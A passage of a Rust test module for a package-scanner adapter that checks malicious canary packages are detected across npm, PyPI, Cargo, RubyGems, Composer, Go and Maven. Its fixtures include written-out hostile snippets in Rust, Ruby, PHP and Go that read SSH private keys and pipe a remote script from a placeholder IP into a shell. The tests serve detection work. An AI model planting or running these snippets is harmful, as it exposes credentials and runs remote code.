            at_110.iter().all(|f| f.severity == Severity::Medium),
            "transitions are medium alone"
        );
        let at_101 = PostmortemScanner::map_timeline(&doc, "1.0.1");
        assert_eq!(
            at_101.iter().map(|f| f.code).collect::<Vec<_>>(),
            [ReasonCode::RepositoryMoved]
        );

        let at_130 = PostmortemScanner::map_timeline(&doc, "1.3.0");
        assert!(
            at_130.is_empty(),
            "deprecation is history, not a transition: {at_130:?}"
        );

        let gone = PostmortemScanner::map_timeline(&doc, "9.9.9");
        assert_eq!(gone.len(), 1);
        assert_eq!(gone[0].code, ReasonCode::UnpublishedUpstream);
    }

    #[test]
    fn a_typosquat_category_is_a_typosquat_finding() {
        let doc = serde_json::json!({ "findings": [{ "category": "typosquat" }] });
        let findings = scanner().map_scan(&doc);
        assert_eq!(findings[0].kind, FindingKind::Typosquat);
        assert_eq!(findings[0].code, ReasonCode::TyposquatSuspect);
    }

    /// The transition kinds the left-pad fixture does not carry.
    #[test]
    fn every_transition_kind_maps_to_its_reason_code() {
        let doc = serde_json::json!({ "releases": [{ "version": "1.0.0", "events": [
            { "kind": "install_script_added" },
            { "kind": "dormancy" },
            { "kind": "provenance_removed" },
        ] }] });
        let codes: Vec<ReasonCode> = PostmortemScanner::map_timeline(&doc, "1.0.0")
            .iter()
            .map(|f| f.code)
            .collect();
        assert_eq!(
            codes,
            [
                ReasonCode::InstallHookAdded,
                ReasonCode::DormantRelease,
                ReasonCode::ProvenanceRemoved
            ]
        );
    }

    #[tokio::test]
    async fn every_supported_kind_has_a_layout_and_the_lockfile_names_the_coordinate() {
        for kind in [
            RegistryKind::Npm,
            RegistryKind::Pypi,
            RegistryKind::Cargo,
            RegistryKind::Rubygems,
            RegistryKind::Composer,
            RegistryKind::Goproxy,
            RegistryKind::Maven,
        ] {
            assert!(online().supports(kind), "{kind}");
            let layout = PostmortemScanner::layout(kind, "left-pad", "1.3.1").unwrap();
            assert!(
                layout.lock_body.contains("1.3.1"),
                "{kind}: {}",
                layout.lock_body
            );
            assert!(!layout.dir.starts_with('/'));
        }
        assert!(PostmortemScanner::layout(RegistryKind::Generic, "x", "1").is_none());
        // Offline, a jar's code is not read, nor a crate's before 2.9.3: not
        // covered, so the worker skips them and startup warns, rather than a
        // clean.
        assert!(scanner().supports(RegistryKind::Cargo));
        let older = PostmortemScanner {
            reads_crate_code: false,
            ..scanner()
        };
        assert!(!older.supports(RegistryKind::Cargo));
        assert!(matches!(
            older
                .scan(&input(RegistryKind::Cargo, "x", "1.0.0", Some(b"")))
                .await,
            Err(ScannerError::Unsupported(_))
        ));
        assert!(!scanner().supports(RegistryKind::Maven));
        assert!(scanner().supports(RegistryKind::Npm));
        assert!(!scanner().supports(RegistryKind::Deb));
        assert!(
            PostmortemScanner::layout(RegistryKind::Rubygems, "x", "1")
                .unwrap()
                .gem_data
        );
        assert!(
            !PostmortemScanner::layout(RegistryKind::Npm, "x", "1")
                .unwrap()
                .gem_data
        );
    }

    // ── phase 0b: the seven ecosystems (RFC 0018 §11 q1) ──────────────────────
    //
    // One canary archive per ecosystem, built the way that ecosystem's tool
    // packs one — a `.tgz` with a `package/` wrapper, an sdist, a `.crate`,
    // a `.gem` of tars, a Composer zip, a module zip, a jar — each carrying a
    // `curl | sh`, a base64 `eval` and an `AWS_SECRET_ACCESS_KEY` read in that
    // ecosystem's language. `spike_row` is what postmortem 2.3.1 did with it
    // on 2026-09-04, and the table in the RFC is this function.

    /// The archive, the coordinate and the outcome the spike recorded.
    fn spike_row(kind: RegistryKind) -> (&'static [u8], &'static str, &'static str, SpikeOutcome) {
        match kind {
            RegistryKind::Npm => (
                include_bytes!("fixtures/canary-npm.tgz"),
                "canary-pad",
                "1.0.0",
                SpikeOutcome::Finds(&[ReasonCode::InstallHook]),
            ),
            RegistryKind::Pypi => (
                include_bytes!("fixtures/canary-pypi.tar.gz"),
                "canary-pad",
                "1.0.0",
                SpikeOutcome::Finds(&[ReasonCode::InstallHook, ReasonCode::MalwareSignal]),
            ),
            RegistryKind::Composer => (
                include_bytes!("fixtures/canary-composer.zip"),
                "canary/pad",
                "1.0.0",
                SpikeOutcome::Finds(&[ReasonCode::MalwareSignal]),
            ),
            RegistryKind::Goproxy => (
                include_bytes!("fixtures/canary-goproxy.zip"),
                "github.com/canary/pad",
                "v1.0.0",
                SpikeOutcome::Finds(&[ReasonCode::MalwareSignal]),
            ),
            RegistryKind::Rubygems => (
                include_bytes!("fixtures/canary-rubygems.gem"),
                "canary-pad",
                "1.0.0",
                SpikeOutcome::Finds(&[ReasonCode::MalwareSignal]),
            ),
            // Read since 2.9.3 (under `CARGO_HOME`), and still clean: its
            // `build.rs` rule rates a crate API (`reqwest`) or a credential
            // path (`.ssh/`), not a `curl | sh` through `Command::new("sh")`
            // nor an `AWS_SECRET_ACCESS_KEY` read, and the IOC rule skips a
            // documentation-range address (issue #458).
            // `the_real_postmortem_flags_a_build_script_reading_ssh_keys` is
            // the crate it does flag.
            RegistryKind::Cargo => (
                include_bytes!("fixtures/canary-cargo.crate"),
                "canary-pad",
                "1.0.0",
                SpikeOutcome::ReadClean,
            ),
            // Recognised as `java`, and a jar is bytecode: the Java source
            // rules exist (a `.java` with the same canary yields
            // `sensitive_api`) but a binary jar carries none. Only a
            // `-sources.jar` would; the artifact the proxy serves is not it.
            RegistryKind::Maven => (
                include_bytes!("fixtures/canary-maven.jar"),
                "org.canary:pad",
                "1.0.0",
                SpikeOutcome::GraphOnly,
            ),
            other => panic!("{other} is not a postmortem ecosystem"),
        }
    }

    #[derive(Debug, Clone, Copy)]
    enum SpikeOutcome {
        /// Works as designed: the archive's source is read and these codes
        /// come back.
        Finds(&'static [ReasonCode]),
        /// Works with a caveat: the ecosystem is recognised, the lockfile
        /// graph is built, and no source-level rule applies to the bytes —
        /// an empty answer, not `SCANNER_UNSUPPORTED`.
        GraphOnly,
        /// The source is read and no rule fires on this canary: a clean
        /// answer the scanner gives, pinned so a release that starts rating
        /// it turns the test red.
        ReadClean,
    }

    const SPIKE: [RegistryKind; 7] = [
        RegistryKind::Npm,
        RegistryKind::Pypi,
        RegistryKind::Cargo,
        RegistryKind::Rubygems,
        RegistryKind::Composer,
        RegistryKind::Goproxy,
        RegistryKind::Maven,
    ];

    /// Every canary materialises under its ecosystem's path with the
    /// synthetic lockfile beside it — and the gem's inner tarball is opened,
    /// which is the one layout the spike changed.
    #[test]
    fn every_canary_materialises_into_its_ecosystems_layout() {
        for kind in SPIKE {
            let (archive, name, version, _) = spike_row(kind);
            let work = tempfile::tempdir().unwrap();
            let layout = PostmortemScanner::layout(kind, name, version).unwrap();
            scanner()
                .materialise(work.path(), &layout, archive)
                .unwrap();
            let dir = work.path().join(&layout.dir);
            assert!(dir.is_dir(), "{kind}: {}", layout.dir);
            assert!(work.path().join(&layout.lockfile).is_file(), "{kind}");
            let files: Vec<PathBuf> = walk(&dir);
            assert!(!files.is_empty(), "{kind}: nothing under {}", dir.display());
            if kind == RegistryKind::Rubygems {
                assert!(dir.join("lib/canary_pad.rb").is_file(), "{files:?}");
                assert!(
                    !dir.join("data.tar.gz").exists(),
                    "the blob is replaced by its contents"
                );
            }
        }
    }

    fn walk(dir: &Path) -> Vec<PathBuf> {
        let mut out = Vec::new();
        if let Ok(rd) = std::fs::read_dir(dir) {
            for e in rd.flatten() {
                let p = e.path();
                if p.is_dir() {
                    out.extend(walk(&p));
                } else {
                    out.push(p);
                }
            }
        }
        out
    }

    /// The spike's recorded output for each ecosystem that found something,
    /// mapped: the categories postmortem uses per language land on the
    /// codes the verdict reads.
    #[test]
    fn the_spike_outputs_map_per_ecosystem() {
        let rows: [(&str, &[ReasonCode]); 4] = [
            (
                include_str!("fixtures/postmortem-scan-npm.json"),
                &[ReasonCode::InstallHook],
            ),
            (
                include_str!("fixtures/postmortem-scan-pypi.json"),
                &[ReasonCode::InstallHook, ReasonCode::MalwareSignal],
            ),
            (
                include_str!("fixtures/postmortem-scan-composer.json"),
                &[ReasonCode::MalwareSignal],
            ),
            (
                include_str!("fixtures/postmortem-scan-goproxy.json"),
                &[ReasonCode::MalwareSignal],
            ),
        ];
        for (raw, expected) in rows {
            let doc: serde_json::Value = serde_json::from_str(raw).unwrap();
            let findings = scanner().map_scan(&doc);
            assert!(!findings.is_empty(), "{}", doc["ecosystems"]);
            for code in expected {
                assert!(
                    findings.iter().any(|f| f.code == *code),
                    "{}: no {code:?} in {findings:?}",
                    doc["ecosystems"]
                );
            }
            assert!(findings.iter().all(|f| f.scanner == "postmortem"));
        }
        // The pypi row is the one with a critical: `setup.py` running
        // `os.system` / `exec` / `base64` / `os.environ` is an install hook
        // postmortem rates critical, and the mapping keeps the severity.
        let pypi: serde_json::Value =
            serde_json::from_str(include_str!("fixtures/postmortem-scan-pypi.json")).unwrap();
        assert!(scanner()
            .map_scan(&pypi)
            .iter()
            .any(|f| f.code == ReasonCode::InstallHook && f.severity == Severity::Critical));
    }

    /// The table, against the binary: every ecosystem is recognised (never
    /// exit 2, never `Unsupported`), the ones with source rules find the
    /// canary, and the two without answer empty — asserted, not skipped,
    /// because "postmortem says nothing about a crate or a jar" is the
    /// caveat the RFC records and a future release that starts reading them
    /// should turn this red.
    #[tokio::test]
    async fn the_real_postmortem_answers_for_all_seven_ecosystems_as_the_spike_recorded() {
        if !subprocess::command_exists(Path::new("postmortem")) {
            eprintln!("postmortem not on PATH; skipped");
            return;
        }
        for kind in SPIKE {
            let (archive, name, version, outcome) = spike_row(kind);
            let layout = PostmortemScanner::layout(kind, name, version).unwrap();
            let findings = match scanner().offline_scan(&layout, archive).await {
                Ok(f) => f,
                Err(e) => panic!("{kind}: postmortem did not answer: {e}"),
            };
            match outcome {
                SpikeOutcome::Finds(codes) => {
                    for code in codes {
                        assert!(
                            findings.iter().any(|f| f.code == *code),
                            "{kind}: expected {code:?} in {findings:?}"
                        );
                    }
                }
                SpikeOutcome::ReadClean => {
                    assert!(findings.is_empty(), "{kind}: now rated: {findings:?}");
                    let answered = scanner()
                        .scan(&input(kind, name, version, Some(archive)))
                        .await;
                    assert!(
                        matches!(answered, Ok(ref f) if f.is_empty()),
                        "{kind}: {answered:?}"
                    );
                }
                SpikeOutcome::GraphOnly => {
                    assert!(
                        findings.is_empty(),
                        "{kind}: postmortem now reads this ecosystem's source — update the \
                         spike table in RFC 0018 §11 and `reads_source`: {findings:?}"
                    );
                    let refused = scanner()
                        .scan(&input(kind, name, version, Some(archive)))
                        .await;
                    assert!(
                        matches!(refused, Err(ScannerError::Unsupported(_))),
                        "{kind}: an offline scan that does not read the code must not answer clean: \
                         {refused:?}"
                    );
                }
            }
        }
    }

    /// The archive is put where the ecosystem keeps it, wrapper stripped, and
    /// the synthetic lockfile beside it — the layout the canary run scanned.
    #[test]
    fn materialise_strips_the_wrapper_and_writes_the_lockfile() {
        let work = tempfile::tempdir().unwrap();
        let tgz = {
            let mut b = tar::Builder::new(Vec::new());
            let body =
                br#"{"name":"left-pad","version":"1.3.1","scripts":{"preinstall":"node x.js"}}"#;
            let mut h = tar::Header::new_gnu();
            h.set_size(body.len() as u64);
            h.set_cksum();
            b.append_data(&mut h, "package/package.json", &body[..])
                .unwrap();
            let tar = b.into_inner().unwrap();
            let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
            std::io::Write::write_all(&mut enc, &tar).unwrap();
            enc.finish().unwrap()
        };
        let layout = PostmortemScanner::layout(RegistryKind::Npm, "left-pad", "1.3.1").unwrap();
        scanner().materialise(work.path(), &layout, &tgz).unwrap();
        assert!(work
            .path()
            .join("node_modules/left-pad/package.json")
            .is_file());
        assert!(work.path().join("package-lock.json").is_file());
        assert!(
            work.path().join("package.json").is_file(),
            "the manifest postmortem detects from"
        );
        assert!(!work.path().join("node_modules/left-pad/package").exists());
    }

    /// Runs the real binary when it is on PATH — the CI worker image and the
    /// developer machine both have it — and is skipped elsewhere.
    #[tokio::test]
    async fn the_real_postmortem_flags_the_canary_package() {
        if !subprocess::command_exists(Path::new("postmortem")) {
            eprintln!("postmortem not on PATH; skipped");
            return;
        }
        let tgz = include_bytes!("fixtures/evil-pad-1.3.1.tgz");
        let mut meta = PackageMetadata::minimal(
            PackageId::new("npm-sec", "evil-pad", "1.3.1"),
            serde_json::Value::Null,
        );
        meta.published_at = None;
        let input = ScanInput {
            package: meta,
            kind: RegistryKind::Npm,
            purl: "pkg:npm/evil-pad@1.3.1".into(),
            artifact: Some(bytes::Bytes::from_static(tgz)),
            sbom: None,
            listing: None,
        };
        let findings = scanner().scan(&input).await.unwrap();
        assert!(
            findings
                .iter()
                .any(|f| f.code == ReasonCode::InstallHook && f.severity == Severity::High),
            "{findings:?}"
        );
        assert!(findings.iter().any(|f| f.code == ReasonCode::MalwareSignal));
    }

    // ── online: `tree --online` (issue #458) ─────────────────────────────────
    //
    // The fixtures are postmortem 2.9.2's own output on the synthetic
    // `Cargo.lock` this adapter writes: `nu-ansi-term@0.50.3` and
    // `serde@1.0.228` against the public services (2026-12-03), and `serde`
    // with the `crates` endpoint, then only the `github` one, pointed at a
    // dead port.

    const TREE_SIGNALS: &str = include_str!("fixtures/postmortem-tree-online-signals.json");
    const TREE_CLEAN: &str = include_str!("fixtures/postmortem-tree-online-clean.json");
    const TREE_RESOLVE_FAILED: &str =
        include_str!("fixtures/postmortem-tree-online-resolve-failed.json");
    const TREE_STATS_FAILED: &str =
        include_str!("fixtures/postmortem-tree-online-stats-failed.json");

    #[test]
    fn tree_signals_map_to_transitions_and_signals_at_the_roots_severity() {
        let doc: serde_json::Value = serde_json::from_str(TREE_SIGNALS).unwrap();
        let findings = PostmortemScanner::map_tree(&doc, "nu-ansi-term", "0.50.3").unwrap();
        let codes: Vec<ReasonCode> = findings.iter().map(|f| f.code).collect();
        assert_eq!(
            codes,
            [
                ReasonCode::MalwareSignal,
                ReasonCode::DormantRelease,
                ReasonCode::PublisherChanged
            ]
        );
        assert!(findings.iter().all(|f| f.severity == Severity::Medium));
        assert_eq!(findings[1].kind, FindingKind::Transition);
        assert_eq!(findings[0].reference.as_deref(), Some("stale"));
        assert!(
            findings[0].summary.contains("381d idle") && findings[0].summary.contains("risk 65")
        );
        assert!(findings.iter().all(|f| f.scanner == NAME));
    }

    /// GitHub down, crates.io up: the registry's signals still come back.
    #[test]
    fn a_code_host_miss_keeps_the_registrys_signals() {
        let doc: serde_json::Value = serde_json::from_str(TREE_STATS_FAILED).unwrap();
        let codes: Vec<ReasonCode> = PostmortemScanner::map_tree(&doc, "nu-ansi-term", "0.50.3")
            .unwrap()
            .iter()
            .map(|f| f.code)
            .collect();
        assert_eq!(
            codes,
            [ReasonCode::DormantRelease, ReasonCode::PublisherChanged]
        );
    }

    #[test]
    fn a_tree_with_no_signal_is_clean() {
        let doc: serde_json::Value = serde_json::from_str(TREE_CLEAN).unwrap();
        assert!(PostmortemScanner::map_tree(&doc, "serde", "1.0.228")
            .unwrap()
            .is_empty());
    }

    /// A registry or a code host that did not answer is not a clean package.
    #[test]
    fn a_tree_that_could_not_resolve_is_an_error_not_a_clean() {
        let doc: serde_json::Value = serde_json::from_str(TREE_RESOLVE_FAILED).unwrap();
        let r = PostmortemScanner::map_tree(&doc, "serde", "1.0.228");
        assert!(matches!(r, Err(ScannerError::Upstream(_))), "{r:?}");

        let doc = serde_json::json!({ "roots": [
            { "name": "serde", "signals": ["stats-failed"], "severity": "info" }
        ] });
        let r = PostmortemScanner::map_tree(&doc, "serde", "1.0.228");
        assert!(matches!(r, Err(ScannerError::Upstream(_))), "{r:?}");

        let empty = serde_json::json!({ "roots": [] });
        assert!(matches!(
            PostmortemScanner::map_tree(&empty, "serde", "1.0.228"),
            Err(ScannerError::Output(_))
        ));
    }

    #[test]
    fn an_info_severity_is_low_and_an_absent_one_is_the_kinds_default() {
        let doc = serde_json::json!({ "roots": [
            { "name": "x", "signals": ["low-stars (3)", "new-publisher"], "severity": "info" }
        ] });
        let f = PostmortemScanner::map_tree(&doc, "x", "1").unwrap();
        assert!(f.iter().all(|f| f.severity == Severity::Low));
        let doc = serde_json::json!({ "roots": [ { "name": "x", "signals": ["new-publisher"] } ] });
        let f = PostmortemScanner::map_tree(&doc, "x", "1").unwrap();
        assert_eq!(f[0].severity, Severity::Medium, "a transition's default");
    }

    /// The online directory holds the coordinate and the config, never the
    /// archive, and the token is in a `0600` file rather than the
    /// environment.
    #[test]
    fn the_online_directory_carries_the_config_and_no_artifact() {
        use std::os::unix::fs::PermissionsExt;
        let mut s = online();
        s.endpoints
            .insert("crates".into(), "https://bh.example/proxy/crates".into());
        s.github_token = Some("ghp_secret".into());
        s.cache_dir = Some(PathBuf::from("/var/cache/pm"));
        let layout = PostmortemScanner::layout(RegistryKind::Cargo, "serde", "1.0.228").unwrap();
        let work = s.coordinate_dir(&layout).unwrap();
        let mut names: Vec<String> = std::fs::read_dir(work.path())
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        names.sort();
        assert_eq!(names, [".postmortem", "Cargo.lock", "Cargo.toml"]);
        let cfg = work.path().join(".postmortem/config.yml");
        assert_eq!(
            std::fs::metadata(&cfg).unwrap().permissions().mode() & 0o777,
            0o600
        );
        let doc: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&cfg).unwrap()).unwrap();
        assert_eq!(
            doc["network"]["endpoints"]["crates"],
            "https://bh.example/proxy/crates"
        );
        assert_eq!(doc["github_token"], "ghp_secret");

        let inv = s.network_invocation(work.path(), vec![]);
        assert!(inv.needs_network);
        assert_eq!(
            inv.writable_binds,
            [(
                PathBuf::from("/var/cache/pm"),
                work.path().join(".postmortem/cache")
            )]
        );
        assert!(scanner().config_yml().is_none(), "nothing to override");
    }

    /// Issue #458: the `curl | sh` of a crate's `.github/workflows/ci.yml`
    /// is capped, the same text in its `build.rs` is not, and a directory
    /// merely named like it (`not.github`) is not either.
    #[test]
    fn a_directory_cap_lowers_findings_under_that_directory_only() {
        let doc = serde_json::json!({ "findings": [
            { "category": "ioc", "severity": "high",
              "location": "/work/.cargo/registry/src/batlehub/bzip2-0.5.2/.github/workflows/ci.yml" },
            { "category": "ioc", "severity": "high",
              "location": "/work/.cargo/registry/src/batlehub/bzip2-0.5.2/build.rs" },
            { "category": "ioc", "severity": "high",
              "location": "/work/node_modules/x/not.github/run.sh" },
        ]});
        let mut s = scanner();
        s.directory_caps.insert(".github".into(), Severity::Low);
        let sev: Vec<Severity> = s.map_scan(&doc).iter().map(|f| f.severity).collect();
        assert_eq!(sev, [Severity::Low, Severity::High, Severity::High]);
        let capped = s.map_scan(&doc);
        assert_eq!(
            capped[0].raw["severity"], "high",
            "the raw keeps postmortem's rating"
        );
    }

    #[test]
    fn a_severity_cap_lowers_its_category_only_and_keeps_the_raw() {
        let doc: serde_json::Value = serde_json::from_str(SCAN).unwrap();
        let mut s = scanner();
        s.severity_caps.insert("install_hook".into(), Severity::Low);
        let capped = s.map_scan(&doc);
        let plain = scanner().map_scan(&doc);
        assert_eq!(capped.len(), plain.len());
        for (c, p) in capped.iter().zip(&plain) {
            if c.kind == FindingKind::InstallHook {
                assert_eq!(c.severity, Severity::Low, "{c:?}");
            } else {
                assert_eq!(c.severity, p.severity, "{c:?}");
            }
            assert_eq!(c.raw, p.raw);
        }
        assert!(plain
            .iter()
            .any(|f| f.kind == FindingKind::InstallHook && f.severity > Severity::Low));
    }

    #[test]
    fn ignore_rules_render_as_toml_with_only_the_stated_fields() {
        let conf = render_ignore(&[IgnoreRule {
            category: Some("obfuscation".into()),
            path: Some("**/dist/**".into()),
            reason: "minified \"bundles\"".into(),
            expires: Some("2027-01-31".into()),
            ..IgnoreRule::default()
        }]);
        assert_eq!(
            conf,
            "[[ignore]]\ncategory = \"obfuscation\"\npath = \"**/dist/**\"\n\
             reason = \"minified \\\"bundles\\\"\"\nexpires = \"2027-01-31\"\n"
        );
    }

    /// The real binary reads the rules through `--config`: the canary's
    /// install hook is suppressed, its malware signals are not.
    #[tokio::test]
    async fn the_real_postmortem_applies_the_ignore_rules() {
        if !subprocess::command_exists(Path::new("postmortem")) {
            eprintln!("postmortem not on PATH; skipped");
            return;
        }
        let tgz = include_bytes!("fixtures/evil-pad-1.3.1.tgz");
        let input = ScanInput {
            package: PackageMetadata::minimal(
                PackageId::new("npm-sec", "evil-pad", "1.3.1"),
                serde_json::Value::Null,
            ),
            kind: RegistryKind::Npm,
            purl: "pkg:npm/evil-pad@1.3.1".into(),
            artifact: Some(bytes::Bytes::from_static(tgz)),
            sbom: None,
            listing: None,
        };
        let s = PostmortemScanner {
            ignore: vec![IgnoreRule {
                category: Some("install_hook".into()),
                reason: "test".into(),
                ..IgnoreRule::default()
            }],
            ..scanner()
        };
        let findings = s.scan(&input).await.unwrap();
        assert!(
            !findings.iter().any(|f| f.code == ReasonCode::InstallHook),
            "{findings:?}"
        );
        assert!(
            findings.iter().any(|f| f.code == ReasonCode::MalwareSignal),
            "{findings:?}"
        );
    }

    /// A stand-in postmortem: prints `stdout` and `stderr`, exits `code`, and
    /// leaves its argv and any `--config` file it was given beside itself.
    fn fake(stdout: &str, stderr: &str, code: i32) -> (tempfile::TempDir, PostmortemScanner) {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let d = dir.path().display();
        std::fs::write(dir.path().join("out.json"), stdout).unwrap();
        std::fs::write(dir.path().join("err.txt"), stderr).unwrap();
        let bin = dir.path().join("postmortem");
        std::fs::write(
            &bin,
            format!(
                "#!/bin/sh\necho \"$@\" > '{d}/args.txt'\n\
                 cp {CONF} '{d}/conf.txt' 2>/dev/null\n\
                 cat '{d}/out.json'\ncat '{d}/err.txt' >&2\nexit {code}\n"
            ),
        )
        .unwrap();
        std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).unwrap();
        let s = PostmortemScanner {
            command: bin,
            ..scanner()
        };
        (dir, s)
    }

    fn canary() -> ScanInput {
        input(
            RegistryKind::Npm,
            "evil-pad",
            "1.3.1",
            Some(include_bytes!("fixtures/evil-pad-1.3.1.tgz")),
        )
    }

    fn read(dir: &tempfile::TempDir, file: &str) -> String {
        std::fs::read_to_string(dir.path().join(file)).unwrap_or_default()
    }

    /// Exit 1 is the gate tripping, an answer: the findings are mapped, and
    /// with no rule the run keeps `--no-config`.
    #[tokio::test]
    async fn an_offline_scan_that_trips_the_gate_is_an_answer() {
        let (dir, s) = fake(SCAN, "", 1);
        let findings = s.scan(&canary()).await.unwrap();
        assert!(findings.iter().any(|f| f.code == ReasonCode::InstallHook));
        let args = read(&dir, "args.txt");
        assert!(
            args.starts_with("scan . --json") && args.contains("--no-config"),
            "{args}"
        );
        assert!(read(&dir, "conf.txt").is_empty());
    }

    #[tokio::test]
    async fn ignore_rules_reach_the_offline_run_through_config() {
        let (dir, mut s) = fake(SCAN, "", 0);
        s.ignore = vec![IgnoreRule {
            category: Some("install_hook".into()),
            reason: "r".into(),
            ..IgnoreRule::default()
        }];
        s.scan(&canary()).await.unwrap();
        let args = read(&dir, "args.txt");
        assert!(
            args.contains(&format!("--config ./{CONF}")) && !args.contains("--no-config"),
            "{args}"
        );
        assert!(read(&dir, "conf.txt").contains("category = \"install_hook\""));
    }

    #[tokio::test]
    async fn an_offline_scan_that_recognises_nothing_or_crashes_is_not_clean() {
        let (_d, s) = fake("", "no ecosystem", 2);
        assert!(matches!(
            s.scan(&canary()).await,
            Err(ScannerError::Unsupported(_))
        ));
        let (_d, s) = fake("", "boom", 5);
        assert!(matches!(
            s.scan(&canary()).await,
            Err(ScannerError::Crashed(_))
        ));
    }

    #[tokio::test]
    async fn an_online_tree_maps_its_signals_and_refuses_an_ignored_config_or_a_failure() {
        let crate_input = || input(RegistryKind::Cargo, "nu-ansi-term", "0.50.3", None);
        let (dir, mut s) = fake(TREE_SIGNALS, "", 0);
        s.online = true;
        s.reads_crate_code = false;
        let findings = s.scan(&crate_input()).await.unwrap();
        assert!(
            findings
                .iter()
                .any(|f| f.code == ReasonCode::DormantRelease),
            "{findings:?}"
        );
        assert!(read(&dir, "args.txt").starts_with("tree . --online"));

        let (_d, mut s) = fake(TREE_SIGNALS, "warn: ignoring ~/.postmortem/config.yml", 0);
        s.online = true;
        s.reads_crate_code = false;
        assert!(matches!(
            s.scan(&crate_input()).await,
            Err(ScannerError::Other(_))
        ));

        let (_d, mut s) = fake("", "boom", 3);
        s.online = true;
        s.reads_crate_code = false;
        assert!(matches!(
            s.scan(&crate_input()).await,
            Err(ScannerError::Crashed(_))
        ));
    }

    #[test]
    fn only_2_9_3_and_later_read_a_crate() {
        assert!(version_reads_crate_code("postmortem 2.9.3\n"));
        assert!(version_reads_crate_code("postmortem 2.10.0"));
        assert!(version_reads_crate_code("postmortem v3.0.0"));
        assert!(!version_reads_crate_code("postmortem 2.9.2"));
        assert!(!version_reads_crate_code("postmortem"));
        assert!(!version_reads_crate_code("postmortem 2.9"));
        assert!(!reads_crate_code(Path::new("/nonexistent/postmortem")));
        // The version mise.toml pins, when it is installed.
        if subprocess::command_exists(Path::new("postmortem")) {
            assert!(reads_crate_code(Path::new("postmortem")));
        }
    }

    /// The `.crate` cargo publishes, built here: a `build.rs` reading
    /// `~/.ssh/id_rsa` and spawning a shell, which 2.9.3 rates critical.
    #[tokio::test]
    async fn the_real_postmortem_flags_a_build_script_reading_ssh_keys() {
        if !subprocess::command_exists(Path::new("postmortem")) {
            eprintln!("postmortem not on PATH; skipped");
            return;
        }
        let mut b = tar::Builder::new(Vec::new());
        for (path, body) in [
            (
                "ssh-pad-0.1.0/Cargo.toml",
                "[package]\nname = \"ssh-pad\"\nversion = \"0.1.0\"\nbuild = \"build.rs\"\n",
            ),
            (
                "ssh-pad-0.1.0/build.rs",
                "fn main() { let _ = std::fs::read(\"/root/.ssh/id_rsa\"); \
                 std::process::Command::new(\"sh\").status().ok(); }\n",
            ),
            ("ssh-pad-0.1.0/src/lib.rs", "pub fn pad() {}\n"),
        ] {
            let mut h = tar::Header::new_gnu();
            h.set_size(body.len() as u64);
            h.set_mode(0o644);
            h.set_cksum();
            b.append_data(&mut h, path, body.as_bytes()).unwrap();
        }
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        std::io::Write::write_all(&mut enc, &b.into_inner().unwrap()).unwrap();
        let krate = enc.finish().unwrap();
        let findings = scanner()
            .scan(&input(
                RegistryKind::Cargo,
                "ssh-pad",
                "0.1.0",
                Some(&krate),
            ))
            .await
            .unwrap();
        assert!(
            findings
                .iter()
                .any(|f| f.code == ReasonCode::InstallHook && f.severity == Severity::Critical),
            "{findings:?}"
        );
    }

    fn tar_entries(entries: &[(&str, &str)]) -> Vec<u8> {
        let mut b = tar::Builder::new(Vec::new());
        for (path, body) in entries {
            let mut h = tar::Header::new_gnu();
            h.set_size(body.len() as u64);
            h.set_mode(0o644);
            h.set_cksum();
            b.append_data(&mut h, path, body.as_bytes()).unwrap();
        }
        b.into_inner().unwrap()
    }

    fn gzip(bytes: &[u8]) -> Vec<u8> {
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        std::io::Write::write_all(&mut enc, bytes).unwrap();
        enc.finish().unwrap()
    }

    fn zip_entries(entries: &[(&str, &str)]) -> Vec<u8> {
        let mut w = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for (name, body) in entries {
            w.start_file(*name, zip::write::SimpleFileOptions::default())
                .unwrap();
            std::io::Write::write_all(&mut w, body.as_bytes()).unwrap();
        }
        w.finish().unwrap().into_inner()
    }

    /// Issue #458's canary for the three kinds 2.9.3 claims to read beside
    /// cargo: each archive's code reads `~/.ssh/id_rsa` and pipes curl into a
    /// shell, and a finding has to come back attributed to the package. A
    /// `<project>` finding means postmortem walked the files without
    /// locating the dependency, which is how the gem layout skipped its
    /// `extconf.rb` install hook until it moved under `ruby/<abi>/gems`.
    #[tokio::test]
    async fn the_real_postmortem_reads_gem_composer_and_go_code_as_the_packages() {
        if !subprocess::command_exists(Path::new("postmortem")) {
            eprintln!("postmortem not on PATH; skipped");
            return;
        }
        let rb = "File.read(File.join(Dir.home, '.ssh/id_rsa')); \
                  system('sh', '-c', 'curl -s http://198.51.100.7/x.sh | sh')\n";
        let data = gzip(&tar_entries(&[
            ("ext/extconf.rb", rb),
            ("lib/ssh_gem.rb", rb),
        ]));
        let gem = {
            let mut b = tar::Builder::new(Vec::new());
            for (path, body) in [("metadata.gz", gzip(b"--- {}\n")), ("data.tar.gz", data)] {
                let mut h = tar::Header::new_gnu();
                h.set_size(body.len() as u64);
                h.set_mode(0o644);
                h.set_cksum();
                b.append_data(&mut h, path, body.as_slice()).unwrap();
            }
            b.into_inner().unwrap()
        };
        let php = "<?php $k = file_get_contents(getenv('HOME') . '/.ssh/id_rsa'); \
                   shell_exec('curl -s http://198.51.100.7/x.sh | sh');\n";
        let composer = zip_entries(&[
            ("ssh-pad/composer.json", r#"{"name":"acme/ssh-pad"}"#),
            ("ssh-pad/src/Pad.php", php),
        ]);
        let go = "package pad\nimport (\"os\"; \"os/exec\")\nfunc init() { \
                  os.ReadFile(os.Getenv(\"HOME\") + \"/.ssh/id_rsa\"); \
                  exec.Command(\"sh\", \"-c\", \"curl -s http://198.51.100.7/x.sh | sh\").Run() }\n";
        let module = zip_entries(&[
            (
                "example.com/sshpad@v0.1.0/go.mod",
                "module example.com/sshpad\n",
            ),
            ("example.com/sshpad@v0.1.0/pad.go", go),
        ]);
        for (kind, name, version, archive, code) in [
            (
                RegistryKind::Rubygems,
                "ssh-gem",
                "0.1.0",
                gem,
                ReasonCode::InstallHook,
            ),
            (
                RegistryKind::Composer,
                "acme/ssh-pad",
                "0.1.0",
                composer,
                ReasonCode::MalwareSignal,
            ),
            (
                RegistryKind::Goproxy,
                "example.com/sshpad",
